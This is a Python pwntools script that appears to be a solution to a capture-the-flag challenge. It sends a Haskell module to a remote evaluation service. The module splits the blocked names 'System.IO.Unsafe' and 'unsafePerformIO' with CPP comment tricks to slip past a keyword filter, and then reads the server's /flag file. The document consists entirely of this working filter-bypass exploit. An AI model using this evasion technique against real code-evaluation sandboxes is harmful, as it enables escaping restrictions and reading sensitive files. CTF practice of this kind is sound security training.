#!/usr/bin/env python3
from pwn import *
import re

HOST = "79cd0d95-13be-4c81-b8f1-3441aa8b91b8.play.gaslightctf.cooking"
PORT = 31337

context.log_level = "info"

payload = r"""{-# LANGUAGE CPP #-}

module Payload where

import System.I/**/O.Unsafe (unsafePerformI/**/O)

runMe :: () -> ()
runMe _ =
    unsafePerformI/**/O
        (readFile "/flag" >>= putStr)
"""

io = remote(HOST, PORT, ssl=True)

io.recvuntil(b"EOF`):")
io.send(payload.encode())
io.sendline(b"EOF")

out = io.recvall(timeout=5).decode(errors="replace")
print(repr(out))
print(out)

m = re.search(r"gaslightCTF\{[^}]+\}", out)
if m:
    print(f"[+] FLAG: {m.group(0)}")
else:
    print("[-] Không tìm thấy flag")

io.close()
